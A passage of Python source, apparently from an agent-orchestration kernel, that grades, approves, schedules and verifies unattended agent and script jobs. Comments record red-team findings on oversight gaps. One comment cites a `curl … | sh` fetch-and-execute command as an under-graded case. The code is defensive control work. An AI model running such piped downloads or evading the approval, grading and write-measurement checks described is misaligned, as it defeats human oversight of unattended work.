        raise ValueError(f"this operation fires on '{cron}' ({self._per_day(cron)} times a day) and a "
                         f"{lane} lane would dispatch a body on every firing: {at_most} a day is the "
                         f"bound ([lanes] max_body_firings_per_day). {remedy}")

    def add_operation(self, title: str, intent: str, *, dept: str, cron: str | None = None, event: str | None = None,
                    lane: str | None = None,
                    command: str | None = None, rubric: list[str] | None = None, why: str | None = None,
                    workdir: str | None = None, task_class: str | None = None, risk: str = "normal",
                    project_ref: str | None = None, objective_id: str | None = None, strict: bool = True,
                    deliver: bool = False, imported: bool = False, steps: list | None = None) -> dict:
        """A operation (a cron job, or an event trigger) as a proposal for the approver its grade names. The
        lane is enforced cheapest first: a job the classifier judges deterministic must be a script
        (`command`); a costlier lane than the classifier's needs `why`, which is recorded; a cheaper one
        is raised to the classifier's. A operation runs unattended, so its floor is G2 (G3 when it
        reaches outside the organization). `strict=False` (a planner's operation): a costlier lane than
        the classifier's is lowered to it instead.
        `event` (H7): 'event:<pattern>' — no cron; the runtime that sees a matching event fires it
        (`holon operation fire`), once per [events] cooldown_s; Holon never matches events itself."""
        self._validate_routine_args(title, intent, cron=cron, event=event, lane=lane, command=command)
        if steps is not None:
            problems = contract.step_problems("steps", steps)
            if problems:
                raise ValueError("the operation's steps cannot run: " + "; ".join(problems))
            if command:
                raise ValueError("--command is ONE command; --steps declares the operation's own steps "
                                 "(each with its own command)")
            if lane is not None:
                raise ValueError("a steps operation takes its lane from the kinds it declares "
                                 "(script|shell|call|sleep run by the kernel, agent wakes a body)")
        cls = self.classify(title, intent, command)
        order = list(vocab.LANES)
        notes = []
        if command:
            lane = "script"
            if cls["lane"] and cls["lane"] != "script":
                notes.append(f"the classifier judged this a {cls['lane']} job ({cls['confidence']:.0%}); the rubric "
                             "judge and the verifier will tell whether the command is enough")
        elif steps:
            # The kinds decide the lane: all kernel-run kinds cost nothing per firing, and one
            # body-waking kind means the operation wakes a body when its branch is taken.
            lane = "script" if all(s.get("kind") in vocab.STEP_KINDS_KERNEL
                                   for s in steps if isinstance(s, dict)) else "full"
            self._refuse_unattended_bodies(cron, lane, why=why,
                                           allow_why=False, steps=True)
        elif cls["lane"] == "script" and not why:
            raise ValueError(f"this job looks deterministic (script, {cls['confidence']:.0%}): give it as a script "
                             "with --command (have the department write one: `holon task add`), or say --why an "
                             "agent must do it")
        elif lane is None:
            lane = cls["lane"] if cls["lane"] in ("fast", "full") else "full"
        elif cls["lane"] and order.index(lane) < order.index(cls["lane"]):
            notes.append(f"raised from {lane} to {cls['lane']}: the classifier is {cls['confidence']:.0%} sure it "
                         "needs that much care")
            lane = cls["lane"]
        elif cls["lane"] and order.index(lane) > order.index(cls["lane"]):
            if not why and not strict:
                notes.append(f"lowered from {lane} to {cls['lane']}: the classifier is {cls['confidence']:.0%} sure "
                             "that is enough")
                lane = cls["lane"]
            elif not why:
                raise ValueError(f"the classifier says {cls['lane']} is enough ({cls['confidence']:.0%}); a {lane} "
                                 "operation costs more on every firing: say --why")
        # The cadence rule, in ONE place, and it covers every lane that wakes a body: a job that
        # fires often buys a body on every firing, so the kernel will not spend that unattended
        # unless something has said a body is needed. It used to live inside the `lane is None`
        # branch only, so naming the lane skipped it entirely.
        self._refuse_unattended_bodies(cron, lane, why=why)
        if why:
            notes.append(f"lane chosen by the Chair over the classifier: {why}")
        external = self._external(cls)
        # Outside-reach has two witnesses: the decision model, and the job's own words. The model
        # may be off, rate-limited or down — and then it has no opinion, which used to read as
        # "internal", which for an IMPORT meant the job landed enabled and scheduled. The words
        # are always available, so they are a floor the model cannot lower (I1).
        # Every witness, named. The prose rule reads the job's words; the command rule reads the
        # command — and the recurring route had only the first, so `curl … | sh` was G2 here and
        # G3 by the one-off route, and an operation fires every day, unattended. One helper, both
        # routes. When the classifier has already spoken, its reason is still named beside ours:
        # the approver reads every witness, not one of them.
        outside_why: list[str] = []
        by_name, verbs = self._external_by_name(title, intent)
        if by_name:
            outside_why.append(f"its own words name an outside-reach verb ({verbs}): floor G3")
        by_command, command_why = self._outside_by_command(command, slug=dept, workdir=workdir)
        outside_why.extend(command_why)
        if outside_why:
            external = True
        reasons_by_name = "; ".join(outside_why)
        if imported and cls.get("external_p") is None and not by_name:
            # No opinion from anywhere and no verb named: the kernel cannot tell whether this job
            # reaches outside, so an import lands OFF. Fail closed: the Chair enables it per job
            # (`holon schedule enable`), which is a decision, not a default.
            unjudged = True
        else:
            unjudged = False
        floor = max(2, grading.RISK_FLOOR.get(risk, 1), 3 if external else 0)
        reasons = ["an operation runs unattended on a schedule: floor G2"]
        floor = self._pilot_floor(external, dept, floor, reasons)
        if external:
            if cls.get("external_p") is not None:
                reasons.append(f"the classifier judges it reaches outside the organization "
                               f"(p={cls['external_p']}): floor G3")
            if reasons_by_name:
                reasons.append(reasons_by_name)
        if unjudged:
            reasons.append("the decision model had no opinion and the job names no outside-reach verb: "
                           "an import lands OFF until the Chair enables it")
        if grading.RISK_FLOOR.get(risk, 1) > 2:
            reasons.append(f"risk={risk}: floor G{grading.RISK_FLOOR[risk]}")
        if steps:
            # The operation's own shape is a cost, and an operation's plan never passes through
            # `validate` (the kernel writes it), so the shape is priced HERE, by the same rule a
            # body's plan is priced by. Without this the escalation a steps operation declares
            # was free: the floor read a prose sentence, and a prose sentence wakes nobody.
            shape_reasons: list[str] = []

            def _shape_bump(g: int, why: str) -> None:
                nonlocal floor
                if g > floor:
                    floor = g
                    shape_reasons.append(why)

            floor = grading.complexity_floor([s for s in steps if isinstance(s, dict)], floor, _shape_bump)
            reasons.extend(shape_reasons)
        dept_id = self.org.dept(dept)["id"]
        # The operational note (2026-10-25 red-team): an operation is a promise that something will run
        # on a schedule, and the approver must know whether the department can keep it. The staffing
        # predicate mirrors the claim's reach — the proposal still lands (architecture ahead of
        # staffing is legitimate: the ventures import parked 26 of them), but the Chair approves
        # knowing exactly who is missing. The script lane needs nobody: the kernel is its runner.
        if unstaffed_stages(self.wconn, dept_id, lane):
            reasons.append("unstaffed for its lane: " + staffing_note(self.wconn, dept_id, lane,
                                                                    self.home)
                           + " (the schedule will also refuse to enable until staffed)")
        if deliver and not (self.config.get("notify") or {}).get("command"):
            reasons.append("--deliver is set but no [notify] command is configured: finished results "
                           "will reach nobody until one is (BYLAWS §6 [notify])")
        approver = self.org.resolve_approver({"dept_id": dept_id, "task_class": task_class}, floor, None)
        when = (f"on `{cron}`" if cron else
                f"when a matching event fires it (`{event}`; the runtime that saw it calls `holon operation fire`, "
                "once per cooldown)")
        plan_steps = {"script": f"The kernel runs `{command}` in {workdir or 'its run directory'} {when}; checks and "
                                "the rubric judge each result.",
                      "fast": f"{when[0].upper() + when[1:]}, one agent session does the job; the rubric judge checks "
                              "each result and a verifier sees the unsure ones.",
                      "full": f"{when[0].upper() + when[1:]}, a fresh piece of work is planned, approved, executed and verified."}[lane]
        if steps:
            # The prose sentence is the plan's record; the step list is the operation's payload
            # (where a firing reads it). Two fields, one meaning: the sentence says what happens,
            # the list is what the DAG runs.
            declared = " → ".join(f"{i + 1}:{s.get('kind')}" for i, s in enumerate(steps)
                                  if isinstance(s, dict))
            plan_steps = (f"{when[0].upper() + when[1:]}, the operation runs its declared steps ({declared}): "
                          "the kernel runs what it can for free and a body is woken only where a step says so.")
        return self.work.propose(
            title=f"Operation: {title}", intent=intent, steps=plan_steps,
            apply={"kind": "operation", "cron": cron, "event": event,
                   # I1: an outside-reach import — or one the kernel could not judge — lands OFF;
                   # the Chair enables it per job after review. One bulk approval must never
                   # light an outreach fleet.
                   "starts_disabled": bool(imported and (floor >= 3 or unjudged))},
            approver=approver, grade=floor, task_class=task_class, dept=dept_id, author=self.actor,
            reasons=reasons + notes, body={"lane": lane, "rubric": list(rubric or []), "classification": cls,
                                           "playbook": playbooks.for_routine(title), "deliver": bool(deliver),
                                           **({"command": command} if command else {}),
                                           **({"operation_steps": steps} if steps else {})},
            acceptance="; ".join(rubric) if rubric else None, workdir=workdir, risk=risk, project_ref=project_ref,
            objective_id=objective_id)

    def _apply_operation(self, a: dict) -> None:
        """On approval: the plan becomes a standing (recurring) plan, its schedule starts, and its playbook
        (protocol + rubric, version 1) is written into the department's skills, where refinement improves it.
        The staffing gate (2026-10-25 red-team): a starts-on-approval operation (hand-written, or an
        internal import) whose lane needs a body will not light in a department nobody staffs — the
        approval refuses inside its transaction rather than arm a clock nothing can serve. An
        imported operation that parks OFF (I1) skips the gate: the enable gate holds it instead."""
        self.wconn.execute("UPDATE tasks SET recurring=1 WHERE id=?", (a["_plan"],))
        plan = self.work.get(a["_plan"])
        src = self.work.get(plan["parent_id"])
        body = self.work.output(a["_plan"])["body"]
        if not a.get("starts_disabled") and unstaffed_stages(self.wconn, src["dept_id"], body.get("lane") or "full"):
            raise ValueError("the approval would start an unstaffed schedule: "
                             + staffing_note(self.wconn, src["dept_id"], body.get("lane") or "full",
                                              self.home,
                                              escape="or approve it disabled, then light it with "
                                                     "`holon schedule enable --force` when the Chair "
                                                     "decides the department can serve it"))
        sid = self.schedules.insert("recurring", a.get("cron") or "", template_id=a["_plan"], event=a.get("event"))
        if a.get("starts_disabled"):
            # I1: an outside-reach import (G3+) starts OFF; one bulk approval must never light an
            # outreach fleet. The Chair enables it per job after review (`holon schedule enable`).
            # Appliers run inside the approval's transaction — direct rows, like insert above.
            self.wconn.execute("UPDATE schedules SET enabled=0, next_run_at=NULL WHERE id=?", (sid,))
            self.work._event("schedule", sid, None, "disabled",
                             "outside-reach import: starts off, enabled per job by the Chair")
        slug, name = self._dept_slug(src["dept_id"]), body.get("playbook")
        if slug and name and not playbooks.read(self.skills, slug, name):
            title = src["title"].removeprefix("Operation: ")
            rubric = body.get("rubric") or [src["acceptance"] or f"The result does what was asked: {src['intent'][:300]}",
                                            "The result says what was done and what was found, with evidence"]
            steps = [f"Run `{body['command']}` (the kernel does this; the protocol records why and what to check)"] \
                if body.get("command") else [src["intent"]]
            playbooks.write(self.skills, slug, name, playbooks.render(name, title, src["intent"], steps, rubric))
            self.work._event("skill", f"@{slug}/{name}", None, "changed", "playbook v1, with the operation's approval",
                             actor="kernel")

    def _operations_from_items(self, items: list[dict], approved_by: str | None, author: str) -> list[dict]:
        """Operations a planner (in an approved decomposition) or a retro proposed. The decomposition's
        decider also approves each operation when the operation's grade is theirs to decide; otherwise the
        operation waits for its approver. A job the classifier judges deterministic becomes work to write its
        script instead, since a planner cannot approve code that does not exist yet."""
        out = []
        for c in items:
            dept = self._dept_slug(c["dept"]) if str(c["dept"]).startswith("dept_") else c["dept"]
            try:
                a = self.add_operation(c["title"], c["intent"], dept=dept, cron=c["cron"], lane=c.get("lane"),
                                     command=c.get("command"), rubric=c.get("rubric"), workdir=c.get("workdir"),
                                     task_class=c.get("task_class"), risk=c.get("risk") or "normal",
                                     objective_id=c.get("objective_id"), strict=False)
            except ValueError as e:
                w = self.work.add_work(f"Make operation '{c['title']}' a script", f"{c['intent']}\n\n{e}. Write the "
                                       "script in the department's reach, then propose the operation with its command.",
                                       dept=dept, parent_id=c.get("objective_id"), source="agent", requested_by=author,
                                       task_class=c.get("task_class"))
                out.append({"script_work": w["id"], "title": c["title"]})
                continue
            if approved_by and approved_by in (CHAIR, a["approver"]):
                actor = self.work.actor
                self.work.actor = approved_by
                try:
                    self.decide(a["id"], "approve", f"approved with the decomposition by {approved_by}")
                finally:
                    self.work.actor = actor
                out.append({"operation": a["parent_id"], "title": c["title"], "approved": True})
            else:
                out.append({"operation": a["parent_id"], "title": c["title"], "approval": a["id"],
                            "approver": a["approver"]})
        return out

    def playbook_of(self, work: dict) -> dict | None:
        """The playbook a work follows: its operation's, else its task class's in its department."""
        slug = self._dept_slug(work.get("dept_id"))
        if not slug:
            return None
        plan = self.work.approved_plan(work["id"])
        name = ((plan or {}).get("output") or {"body": {}})["body"].get("playbook")
        if not name and (work.get("requested_by") or "").startswith("recurring:"):
            name = ((self.work.output(work["requested_by"][10:]) or {"body": {}})["body"]).get("playbook")
        if not name and work.get("task_class") and work["task_class"] not in ("objective", "playbook-refinement"):
            name = playbooks.for_class(work["task_class"])
        return playbooks.read(self.skills, slug, name) if name else None

    def operations(self) -> list[dict]:
        out = []
        for s in self.schedules.list():
            if s["kind"] != "recurring":
                continue
            plan = self.work.get(s["template_id"])
            body = (self.work.output(plan["id"]) or {"body": {}})["body"]
            runs = self.wconn.execute(
                  # The counter read the WRONG TABLE. It counted `tasks` -- plan children
                  # that stay `open` until a human closes them -- against `status='done'`,
                  # which that vocabulary never writes, so `done` was always None and
                  # `fired` was the plan count rather than the fire count. `runs` holds
                  # each firing's outcome (succeeded/failed/timeout/running); a plan
                  # task's status is the operation's approval state, not its result.
                  #
                  # Measured 2026-11-23, live instance: the CLI reported
                  # `recon-wellfound (1 fired, 0 done, 0 failed)` while `runs` held 84
                  # firings, 37 succeeded and 36 failed. The surface read as idle while
                  # the system failed 43% of the time.
                  "SELECT count(*), sum(status='succeeded'), "
                  "sum(status IN ('failed','timeout')) FROM runs "
                  "WHERE task_id IN (SELECT id FROM tasks WHERE requested_by=?)",
                  (f"recurring:{plan['id']}",)).fetchone()
            out.append({"id": s["id"], "schedule": s["id"], "work": plan["parent_id"],
                        "enabled": bool(s["enabled"]), "cron": s["cron"], "plan": plan["id"],
                        "title": self.work.get(plan["parent_id"])["title"].removeprefix("Operation: "),
                        "lane": body.get("lane") or "full", "command": body.get("command"),
                        "rubric": body.get("rubric") or [], "next_run_at": s["next_run_at"],
                        "fired": runs[0], "done": runs[1] or 0, "failed": runs[2] or 0})
        return out

    def rubric(self, work: dict) -> list[str]:
        """What a result of this work is judged on: the operation's rubric, else its acceptance criteria."""
        plan = self.work.approved_plan(work["id"])
        r = ((plan or {}).get("output") or {"body": {}})["body"].get("rubric")
        return list(r) if r else [work["acceptance"] or f"The result does what was asked: {work['intent'][:400]}"]

    def judge(self, work: dict, env: dict, run: dict | None = None) -> dict | None:
        """The rubric judge: the decision model's probability that the result meets each criterion, and that
        it is as good as the gold standard. None when the model is off or failed. Each judgment row
        carries the build that ran the result (H10), so pass rates group by build."""
        pb = self.playbook_of(work)
        rubric = (pb["rubric"] if pb and pb["rubric"] else self.rubric(work))[:12]
        gold = self.work.gold_standard(work)
        qs = {f"c{i}": noul(f"Does the result meet this criterion: {c}", "the result shows it is met",
                            "it is not met, or the result does not show it") for i, c in enumerate(rubric)}
        if gold:
            qs["gold"] = noul("Is this result at least as complete and correct as the gold standard (the last "
                              "verified run of the same job)?", "as good or better",
                              "worse, or missing something the gold standard had")
        state = (f"Job: {work['title']}\n{work['intent']}\n\nResult ({env['outcome']}): {env['summary']}\n\n"
                 f"{env['documentation'][:12000]}")
        if gold:
            state += f"\n\n--- Gold standard ({gold['work_id']}) ---\n{gold['summary']}\n{(gold['documentation'] or '')[:6000]}"
            if gold.get("trajectory_text"):
                state += f"\n\nHow the gold standard got there (compacted trajectory):\n{gold['trajectory_text']}"
        a = self._ask("rubric", state, qs)
        if a is None:
            return None
        # A JUDGMENT ON AN EXCERPT IS NOT A JUDGMENT ON THE RESULT. The lane's state
        # budget is a fraction of a large answer's size, so this fires whenever the
        # documentation had to be cut. Recorded on the run's events rather than dropped:
        # the pass rate is only meaningful alongside how much of the result was read.
        # Measured 2026-11-20: the largest real judge state is 11,298 characters against
        # the configured lane's 2,400 -- so 79% of it was being cut before any judge ran.
        cut = getattr(self.decider, "state_truncated", 0)
        if cut:
            self.work._event("task", work["id"], None, None,
                             f"rubric judge read {len(state) - cut:,} of {len(state):,} characters "
                             f"({cut:,} cut to fit the decision lane's context); the scores "
                             "judge an excerpt, not the whole result", actor="kernel")
        scores = {("gold standard" if q == "gold" else rubric[int(q[1:])]): round(p_yes(a[q]), 3) for q in qs}
        # The bar belongs to the lane that ANSWERED, not to the configuration in general: a
        # fallback lane's probabilities are calibrated to itself, so reusing the primary's
        # threshold would silently move every pass/fail boundary. See Decider.pass_bar.
        bar = self.decider.pass_bar(getattr(self.decider, "answered_by", None))
        w = self.work.get(work["id"])
        with write_txn(self.wconn):
            for c, p in scores.items():
                self.wconn.execute("INSERT INTO judgments (work_id, playbook, version, criterion, p, passed, build, created_at)"
                                    " VALUES (?,?,?,?,?,?,?,?)", (work["id"], w["playbook"] or (pb or {}).get("name"),
                                    w["playbook_version"] or (pb or {}).get("version"), c, p,
                                    int(p >= bar), (run or {}).get("harness_build"), now()))
        return {"pass": all(v >= bar for v in scores.values()), "scores": scores}

    def _lane_verification(self, work: dict, run: dict, env: dict) -> dict | None:
        """Script and fast work skip the verifier when nothing calls for one: graded again on what it did
        (beyond its approved grade: a lane breach, which the Chair is told about), then judged against its
        rubric. Unsure, failing, sampled or breaching results keep their verify stage — and so does a
        result with blockers (H-03): the skips never decide what it refused."""
        if work["status"] != "open" or env["outcome"] != "success" or not self.work.latest(work["id"], "verify", "ready") \
                or env.get("blockers"):
            return None
        approved = self.work.approved_plan(work["id"])
        s = self.scope(self._dept_slug(work["dept_id"]))
        # The declared writes are the APPROVED PLAN's, not the result's: the approver read the
        # plan, so the plan is what they are compared against. Only a script is compared — a body
        # reports its own writes and its plan is prose, so there is nothing to compare them with.
        declared = None
        if work["lane"] == "script" and approved:
            declared = (approved["output"]["body"] or {}).get("writes")
        g = grading.grade_plan(self.wconn, work, {"writes": env.get("writes") or [], "grade": "G0",
                                                  "declared_writes": declared,
                                                  "external_effects": env.get("external_effects") or []},
                               self.config, reach=s["roots"], read_only_reach=s["read_roots"])
        if approved and g["floor"] > approved["grade"]:
            why = f"lane breach: a {work['lane']} result graded G{g['floor']} above its approved " \
                  f"G{approved['grade']}: {'; '.join(g['reasons'])}"[:900]
            with write_txn(self.wconn):
                self.work._event("task", work["id"], None, None, why, actor="kernel")
            # A SCRIPT's lane breach does not leave its verify stage on the board. The stage that
            # would consume it is a body, and the whole promise of the lane is that no body runs:
            # a command that wrote more than it was approved for has breached, the Chair is told by
            # the event above, and the work closes rather than waiting for a verifier that will
            # never reach it — measured, before this, every such script stayed `open` forever.
            #
            # It closes as a FAILURE, not a success, and it opens an INCIDENT. Measured
            # 2026-11-13: the work closed `done` with `blocked_reason` empty, and the incident
            # list was EMPTY -- because the incident rule counts failed RUNS, and this command
            # exited 0. So the most severe misbehaviour the lane can detect was recorded as a
            # successful job, with an event nobody reads as the only trace.
            if work["lane"] == "script":
                self._incident(f"Incident: script work {work['id']} breached its approval", why)
                return self.work.skip_verification(work["id"], why, by="checks", failed=True)
            return None
        verdict = self.judge(work, env, run)
        if verdict is None:
            if work["lane"] == "script":
                # An UNSURE judge does not wake a body for a script. The lane's promise is that a
                # command runs with no body, and whether a decision model happens to be configured
                # is not a reason to spend one: with the model off (the default) this skip already
                # applied, so the cost of the token-less lane depended on a config an operator may
                # not know is there — measured, a script work's ready verify stage was claimable by
                # a verifier body while the same script cost nothing with the model off. The judge
                # still acts when it has an opinion, and the lane-breach check above has run.
                return self.work.skip_verification(work["id"], "script exited 0 and its checks passed", by="checks")
            return self._sample_verification(work, run, env) if work["lane"] == "fast" else None
        scores = "; ".join(f"{c[:80]}: {p}" for c, p in verdict["scores"].items())
        pol = self.org.policy(work["dept_id"])
        sampled = work["lane"] == "fast" and autonomy.sampled(f"verify:{run['id']}", pol["verify_sample_rate"])
        with write_txn(self.wconn):
            self.work._event("task", work["id"], None, None,
                             f"rubric {'pass' if verdict['pass'] else 'unsure'}{' (sampled)' if sampled else ''}: "
                             + scores[:800], actor="kernel")
            if not verdict["pass"] or sampled:
                self.work._message("kernel", "Rubric judge (decision model, probability each criterion is met; "
                                   f"{'sampled for a verifier' if sampled else 'below the pass bar'}):\n"
                                   + "\n".join(f"- {c}: {p}" for c, p in verdict["scores"].items()),
                                   f"task:{work['id']}", kind="channel", task_id=work["id"])
        if verdict["pass"] and not sampled:
            return self.work.skip_verification(work["id"], f"rubric judge passed: {scores}"[:900], by="rubric")
        return None

    def run_script(self, stage_id: str | None = None) -> dict | None:
        """Run a ready script stage: the operation's approved command, in its workdir, by the kernel (no agent).
        Its exit code is the outcome; the result goes through checks and the rubric judge like any other."""
        token, token_hash = security.new_token()
        # THE SCRIPT LANE HONOURS THE DEPARTMENT CEILINGS THE BODY LANE HONOURS. It claimed with
        # NO `exclude_depts` at all, so NEITHER ceiling bound it: an instance could declare
        # `max_runs_per_dept_per_day` and the script lane would run every queued stage regardless.
        # Measured by the red-team suite -- four stages started under a ceiling of two.
        got = self.work.claim(Claimant(), ["execute"], "script", stage_id, token_hash,
                              kernel=True,
                              exclude_depts=self.over_budget(), smoke_depts=self.smoke_blocked())
        if got is None:
            return None
        node, run = got
        # THE SCRIPT LANE CLAIMS THROUGH `work.claim` DIRECTLY, SO IT MISSED THE CLOSURE.
        # `_record_capabilities` lives in `claim()` -- and this path never goes through it, so every
        # script run was absent from the auditor's first question. Measured 2026-11-14: two
        # freelance-agency execute runs at 09:00, a department pooling 15 units, and no rows.
        # AND IT IS IN THE SAME TRANSACTION AS THE RUN PATHS, LIKE THE BODY LANE. The body lane's
        # closure moved into `write_txn(self.work.conn)` because a bare `executemany` on an
        # autocommit connection took the WAL write lock once per row (~7.5 rows per claim, 18,000
        # over 2,400 runs) and a crash between the insert and `set_run_paths` left a `running` run
        # with a partial closure. The script lane's closure was still bare when that was fixed, so
        # it carried the same cost and the same crash window. One transaction, through the same
        # connection `Work.claim` already used -- two connections writing one SQLite file in WAL
        # would take the lock twice.
        with write_txn(self.work.conn):
            self._record_capabilities(run["id"], self._dept_slug(node["dept_id"]))
        cmd = self.work.approved_plan(node["parent_id"])["output"]["body"]["command"]
        # And the same rule for the ONE-OFF form. Measured 2026-11-12: a script stage whose
        # command was an absolute path under the operator's organism tree -- a file that no
        # longer exists — ran anyway, exited 2, and was recorded as a failed RUN. The stage
        # returns to ready, the schedule fires it again tomorrow, and the ledger reports a
        # work item that "failed" when the truth is that its command is gone.
        #
        # A command that does not resolve is not run. The schedule that produced this work is
        # turned off with the reason, and the run is recorded as what it is.
        if not self._command_resolves(cmd):
            missing = cmd.split(" ")[0]
            rdir = self.home.run_dir(run["id"])
            rdir.mkdir(parents=True, exist_ok=True)
            why = f"its command does not resolve on this machine: {missing}"
            (rdir / "driver.log").write_text(
                f"$ {cmd}\nREFUSED: {why}\n"
                "a schedule that cannot run its own command is not a schedule")
            self.work.set_run_paths(run["id"], str(rdir), str(rdir / "driver.log"))
            for sid in self.wconn.execute(
                    "SELECT id FROM schedules WHERE template_id IN (SELECT id FROM tasks WHERE id=?)",
                    (node["parent_id"],)):
                self.schedules.set_enabled(sid[0], False)
                with write_txn(self.wconn):
                    self.work._event("schedule", sid[0], None, None,
                                     f"disabled: {why}", actor="kernel")
            return self.submit(run["id"], {"outcome": "failure", "summary": why,
                                           "documentation": why}, 2)
        rdir = self.home.run_dir(run["id"])
        rdir.mkdir(parents=True, exist_ok=True)
        if self.isolation:
            isolation.share_run_dir(rdir, self.isolation["agent_user"])
        cwd = node["workdir"] if node.get("workdir") and Path(node["workdir"]).is_dir() else str(rdir)
        # What the command actually WROTE, measured rather than declared. The author declares a
        # `writes` list and the approver reads it, but nothing ever looked at the filesystem — so a
        # command approved to write one file could write anywhere its reach allows, unattended,
        # and the lane-breach check (which grades the writes a result leaves behind) graded an
        # empty list and passed. A body's writes are measured from its result; a script's are now
        # measured from its filesystem.
        # The workdir AND its parent — the task's own area — plus the department's reach.
        # The workdir alone cannot see the write the "outside the task workdir" rule is about.
        def alive() -> bool:
            """Is this run still the organization's? The same hook the body path has.

            A script's command is the kernel's OWN child: the tick that claimed the stage runs it,
            and nothing else knows it is there. So when the run is closed under it — a cancel
            (`holon task cancel`, which closes the run 'abandoned') — the command has to be stopped
            here, or it keeps running with nobody watching it. Measured 2026-11-12 (red-team of the
            execution): the cancel left the command running (its marker file was written after the
            cancel was issued), the result was discarded with "run ... is 'abandoned' (late result
            after lease expiry is discarded)", and the work's record showed only
            `execute [cancelled]` — no output, no exit code, no trace that the command ever ran.

            `Work.heartbeat` is the BODY path's liveness call and it answers both questions at once:
            it renews the run's lease while the command runs, and it raises the moment the run row
            is no longer 'running'. The script runner never called it, so a script run's lease stood
            at its claim-time value for the whole run — and a lease sweep could reclaim the stage
            while the command was still going, `_retry_or_fail` queued it again and the tick ran the
            SAME COMMAND A SECOND TIME, concurrently. Measured with the execute lease shortened
            in-process: START-17 / START-22 / END-17 / END-22, the first result discarded with
            "run ... is 'timeout'". Renewal, not a clamp on `lanes.script_timeout_s`: the command's
            own budget (600 s) still bounds it, and an operator who sets a longer one gets it run
            instead of refused.
            """
            try:
                self.work.heartbeat(run["id"])
                return True
            except TransitionError:      # the run is over (a cancel, a sweep): stop the command
                return False
            except sqlite3.Error:        # the database is busy: a command is not killed for that
                return True

        cwd_path = Path(cwd)
        reachable = [cwd_path, cwd_path.parent]
        reachable += [Path(r).expanduser() for r in self.scope(
            self._dept_slug(node["dept_id"])).get("roots") or []]
        # The command's own words name paths, and a write outside every scanned root was not
        # measured AT ALL: the roots cover the task's own area and the department's reach, so a
        # command that appended to a file elsewhere wrote where nothing looked -- and the lane's
        # whole promise is that what a command did is measured, not declared. The paths the PRICE
        # reads (`_outside_by_command` -- they are what makes a command G3) are scanned now, so
        # what it did beside them is measured too. Bounded by the same cap, and the summary says
        # so when the scan is partial.
        for named in sorted(set(re.findall(r"(?:^|[\s>'\"])(/[\w./-]+)", cmd or ""))):
            if named in SCRIPT_IGNORED_PATHS:
                continue
            candidate = Path(named).expanduser()
            target = candidate if candidate.is_dir() else candidate.parent
            try:
                if target.is_dir():
                    reachable.append(target)
            except OSError:
                continue
        reachable = list(dict.fromkeys(reachable))
        before, _ = _snapshot(reachable)
        code, output = self._exec(cmd, cwd, {"HOLON_WORK_ID": node["parent_id"]},
                                  int(self.config["lanes"]["script_timeout_s"]), alive=alive,
                                  alive_every_s=SCRIPT_ALIVE_EVERY_S)
        after, partial = _snapshot(reachable)
        measured = _writes_between(before, after, reachable)
        (rdir / "driver.log").write_text(f"$ {cmd}\n[cwd] {cwd}\n[exit] {code}\n{output}")
        self.work.set_run_paths(run["id"], str(rdir), str(rdir / "driver.log"))
        # The result a person reads later is the command's OWN output, and it used to be the last
        # 8000 characters of it — the rest lived only in driver.log, which the collector deletes.
        # Measured: 8,007 of 12,137 characters kept, and the beginning (what the command was doing)
        # was the part dropped, so a command that printed a lot and then failed showed only the
        # failure. Both ends are kept now, and the middle says how much was elided.
        declared = (self.work.approved_plan(node["parent_id"])["output"]["body"] or {}).get("writes") or []
        # A measurement that hit its cap is PARTIAL, and a partial measurement must not read as a
        # complete one: the summary says so, so the record never claims to have seen everything
        # when it did not.
        summary = f"`{cmd}` exited {code}"
        if partial:
            # BOTH numbers, because they are two halves of one fact: how big the tree is, and how
            # much of it was looked at. A reader holding only the cap cannot tell whether to raise
            # it or to look somewhere else for what was missed.
            summary += (f"; the write scan reached its cap ({len(after)} of "
                        f"{SCRIPT_WRITE_SCAN_MAX} entries), so the list of writes is PARTIAL")
        # The scan's BOUNDARY is stated, because a bounded measurement that reads as a whole one
        # is the defect class this series is about: what was covered, so the reader knows what
        # was not looked at.
        summary += ("; the write scan covered " + ", ".join(str(r) for r in reachable)[:400]
                    + " -- a write outside those roots was not measured")
        env = {"outcome": "success" if code == 0 else "failure", "summary": summary,
               "writes": measured,
               "documentation": f"```\n{_keep_both_ends(output, SCRIPT_OUTPUT_CHARS).strip() or '(no output)'}\n```"}
        try:
            return self.submit(run["id"], env, code)
        except TransitionError as e:
            # The run was closed while its command ran: a cancel ('abandoned') or a lease sweep
            # ('timeout'). The command DID run — its output and its exit code are in driver.log —
            # and a raise here kills the heartbeat that was running it, so the result is RECORDED
            # on the work's trail instead of being raised away. (The body path keeps its own rule:
            # a late body result is still a contract breach. This is the script path only.)
            if self.work.get_run(run["id"])["status"] == "running":
                raise
            status = self.work.get_run(run["id"])["status"]
            stopped = "[stopped:" in output
            note = (f"the command {'was stopped' if stopped else 'finished'} after its run was closed "
                    f"({status}): {e}. The run is over, so the result is not the organization's; "
                    f"the command's output is in driver.log.")
            with write_txn(self.wconn):
                self.work._event("task", node["id"], None, None, note, actor="kernel")
            return {"work": self.work.get(node["parent_id"]), "run": run["id"], "stopped": stopped,
                    "closed": status, "exit_code": code}

    def route_dept(self, title: str, intent: str) -> dict:
        """Which department should own new work, from their missions. `dept` is None when the model is off or
        unsure: the work then goes to the executive, whose CEO shapes and routes it."""
        depts = [d for d in self.org.depts() if d["slug"] != EXECUTIVE]
        if len(depts) < 2:
            return {"dept": depts[0]["slug"] if depts else None, "source": "only one"}
        a = self._ask("routing", f"Work: {title}\n\n{intent}", {"dept": choice(
            "Which department should own this work?",
            {d["slug"]: f"{d['name']}: {d.get('mission') or ''}"[:300] for d in depts})})
        if a is None:
            return {"dept": None, "source": "off" if not self.decider.on else "failed", "error": self.decider.error}
        slug, conf = picked(a["dept"])
        return {"dept": slug if conf >= float(self.decider.cfg["min_confidence"]) else None, "model_dept": slug,
                "confidence": round(conf, 3), "source": "classifier"}

    def _failure_cause(self, task_id: str) -> str:
        """Failure triage for an incident: the MEASURED cause of the last failed run.

        The kernel classifies every failed run from its own log when the run ends
        (holon.execution.failure), so the incident names a measurement instead of a model's guess.
        Measured 2026-11-06: the incidents on the live instance carried "Likely cause (decision
        model, 89%): environment: a missing tool, file, permission, credential or network path" —
        a guess, and the corpus says 263 of the failures were one permission fault and 40 were one
        route timeout. The decision model is still asked when the log says nothing a rule can
        classify: a guess labelled as a guess beats silence.
        """
        r = self.wconn.execute("SELECT log_path, failure_class FROM runs WHERE task_id=? AND status IN "
                               "('failed','timeout') AND log_path IS NOT NULL ORDER BY started_at DESC LIMIT 1",
                               (task_id,)).fetchone()
        recorded = (r["failure_class"] if r else None)
        if recorded and recorded != "unknown":
